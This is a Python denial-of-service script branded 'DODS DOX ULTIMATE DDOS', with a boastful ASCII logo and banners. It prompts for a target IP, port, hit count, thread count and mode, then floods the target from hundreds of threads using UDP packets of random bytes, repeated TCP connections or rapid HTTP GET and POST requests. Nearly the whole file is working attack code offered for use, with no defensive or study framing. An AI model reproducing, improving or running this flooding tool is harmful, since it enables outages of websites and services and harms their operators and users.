#!/usr/bin/env python3
import socket
import threading
import time
import random
import sys
import os
import requests
from colorama import Fore, Style, init
init(autoreset=True)

# ===== COLORS =====
R = Fore.RED
G = Fore.GREEN
Y = Fore.YELLOW
C = Fore.CYAN
W = Fore.WHITE
M = Fore.MAGENTA
B = Fore.BLUE

# ===== CLEAR =====
os.system('cls' if os.name == 'nt' else 'clear')

# ===== BIG LOGO =====
print(f"""
{R}   ██████╗  ██████╗ ██████╗ ███████╗
{R}   ██╔══██╗██╔═══██╗██╔══██╗██╔════╝
{R}   ██║  ██║██║   ██║██████╔╝███████╗
{R}   ██║  ██║██║   ██║██╔══██╗╚════██║
{R}   ██████╔╝╚██████╔╝██║  ██║███████║
{R}   ╚═════╝  ╚═════╝ ╚═╝  ╚═╝╚══════╝
{R}   ██████╗  ██████╗ ██╗  ██╗
{R}   ██╔══██╗██╔═══██╗╚██╗██╔╝
{R}   ██║  ██║██║   ██║ ╚███╔╝ 
{R}   ██║  ██║██║   ██║ ██╔██╗ 
{R}   ██████╔╝╚██████╔╝██╔╝ ██╗
{R}   ╚═════╝  ╚═════╝ ╚═╝  ╚═╝
{R}████████████████████████████████████
{R}███  {W}DODS DOX {R}███  {Y}ULTIMATE DDOS {R}███
{R}███  {C}901 {R}███  {M}40K+ HITS/SEC {R}███
{R}████████████████████████████████████
""")

# ========================================
# CONFIG
# ========================================
TARGET_IP = input(f"{G}ENTER TARGET IP: {W}").strip()
TARGET_PORT = int(input(f"{G}ENTER TARGET PORT: {W}").strip())
HITS = int(input(f"{G}ENTER HITS TO SEND (e.g., 40000): {W}").strip())
THREADS = int(input(f"{G}ENTER THREADS (default 500): {W}").strip() or "500")
MODE = input(f"{G}MODE (udp/tcp/http): {W}").strip().lower() or "udp"

if not TARGET_IP or not TARGET_PORT:
    print(f"{R}ERROR: TARGET REQUIRED")
    sys.exit(1)

# ========================================
# ATTACK ENGINE
# ========================================
hit_count = 0
lock = threading.Lock()
stop = threading.Event()

def udp_flood():
    global hit_count
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    data = random._urandom(1024)
    while not stop.is_set():
        try:
            sock.sendto(data, (TARGET_IP, TARGET_PORT))
            with lock:
                hit_count += 1
                if hit_count >= HITS:
                    stop.set()
        except:
            pass

def tcp_flood():
    global hit_count
    while not stop.is_set():
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.connect((TARGET_IP, TARGET_PORT))
            sock.send(b"GET / HTTP/1.1\r\n\r\n" * 100)
            sock.close()
            with lock:
                hit_count += 1
                if hit_count >= HITS:
                    stop.set()
        except:
            pass

def http_flood():
    global hit_count
    session = requests.Session()
    while not stop.is_set():
        try:
            session.get(f"http://{TARGET_IP}:{TARGET_PORT}", timeout=1)
            session.post(f"http://{TARGET_IP}:{TARGET_PORT}", data={"x": "y"}, timeout=1)
            with lock:
                hit_count += 2
                if hit_count >= HITS:
                    stop.set()
        except:
            pass

# ========================================
# LAUNCH
# ========================================
print(f"{R}[+] STARTING DODS DOX ATTACK...")
print(f"{Y}[*] TARGET: {TARGET_IP}:{TARGET_PORT}")
print(f"{Y}[*] HITS: {HITS}")
print(f"{Y}[*] THREADS: {THREADS}")
print(f"{Y}[*] MODE: {MODE.upper()}\n")

start = time.time()

threads = []
target_func = udp_flood if MODE == "udp" else tcp_flood if MODE == "tcp" else http_flood

for _ in range(THREADS):
    t = threading.Thread(target=target_func)
    t.daemon = True
    t.start()
    threads.append(t)

# مراقبة التقدم
while not stop.is_set():
    progress = int((hit_count / HITS) * 100) if HITS > 0 else 0
    print(f"\r{R}[*] HITS: {hit_count}/{HITS} | {progress}%", end="")
    time.sleep(0.5)

for t in threads:
    t.join(timeout=0.1)

end = time.time()
elapsed = end - start

# ========================================
# RESULT
# ========================================
print(f"""
{R}╔══════════════════════════════════════════════════════════════╗
{R}║                     {C}ATTACK COMPLETE {R}║
{R}╠══════════════════════════════════════════════════════════════╣
{R}║  {Y}TARGET              {C}► {TARGET_IP}:{TARGET_PORT}
{R}║  {Y}TOTAL HITS          {C}► {hit_count}
{R}║  {Y}TIME ELAPSED        {C}► {elapsed:.2f} SECONDS
{R}║  {Y}SPEED               {C}► {int(hit_count / elapsed if elapsed > 0 else 0)} HITS/SEC
{R}╚══════════════════════════════════════════════════════════════╝
""")

print(f"{R}██████████████████████████████████████████████████████████")
print(f"{R}███   {C}DODS DOX {R}███   {Y}901 HAS STRUCK {R}███")
print(f"{R}██████████████████████████████████████████████████████████")
print(f"{M}😈")